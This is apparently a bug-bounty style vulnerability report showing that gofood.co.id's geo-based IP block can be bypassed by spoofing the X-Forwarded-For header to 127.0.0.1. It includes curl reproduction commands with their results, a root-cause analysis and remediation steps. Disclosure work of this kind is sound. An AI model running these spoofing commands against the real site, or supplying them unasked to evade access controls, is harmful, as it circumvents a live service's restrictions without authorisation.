# IP-Based Access Control Bypass via X-Forwarded-For Header on gofood.co.id

## Summary

The GoFood platform at `gofood.co.id` enforces geo-based IP restriction that blocks access from non-Indonesian IP addresses (HTTP 403). This restriction can be bypassed by injecting `X-Forwarded-For: 127.0.0.1` in the request, which causes the backend to trust the spoofed IP instead of the actual client IP. The control test with a random public IP (`203.0.113.7`) correctly returns 403, confirming the backend specifically trusts loopback addresses.

## Severity

**Medium** — Access control bypass exposing the full consumer web application to restricted regions.

## Affected Asset

`https://gofood.co.id`

---

## Steps to Reproduce

### 1. Normal request (blocked)

```bash
curl -sk -o /dev/null -w "%{http_code} size:%{size_download}" "https://gofood.co.id"
```

**Result:** `403 size:2810`

### 2. Bypass with X-Forwarded-For

```bash
curl -sk -o /dev/null -w "%{http_code} size:%{size_download}" -H "X-Forwarded-For: 127.0.0.1" "https://gofood.co.id"
```

**Result:** `200 size:114127` — Full GoFood application loads including server-rendered content, restaurant listings, and navigation.

### 3. Control test (random IP still blocked)

```bash
curl -sk -o /dev/null -w "%{http_code} size:%{size_download}" -H "X-Forwarded-For: 203.0.113.7" "https://gofood.co.id"
```

**Result:** `403 size:2810` — Confirms the bypass is specific to trusted IPs, not all X-Forwarded-For values.

### 4. X-Real-IP does not bypass

```bash
curl -sk -o /dev/null -w "%{http_code}" -H "X-Real-IP: 127.0.0.1" "https://gofood.co.id"
```

**Result:** `403` — Only X-Forwarded-For is trusted.

## Impact

- **Geo-restriction bypass**: Users from restricted regions can access the full GoFood consumer platform
- **Regulatory compliance risk**: Geo-restrictions may be in place for licensing or regulatory reasons
- **Backend IP trust issue**: The reverse proxy or load balancer is not stripping or overwriting the X-Forwarded-For header from client requests, allowing IP spoofing

## Root Cause

The backend server (or middleware) uses the first value from the `X-Forwarded-For` header for IP-based access control decisions without ensuring it was set by a trusted proxy. Client-supplied `X-Forwarded-For` values should be stripped at the edge (load balancer/CDN) before the request reaches the application.

## Suggested Remediation

1. **Strip client-supplied X-Forwarded-For** at the edge proxy/CDN before forwarding requests
2. **Use the connecting IP** (from the TCP connection or the last hop in X-Forwarded-For set by a trusted proxy) for access control decisions
3. **Configure the application** to use a trusted proxy chain rather than blindly trusting client headers
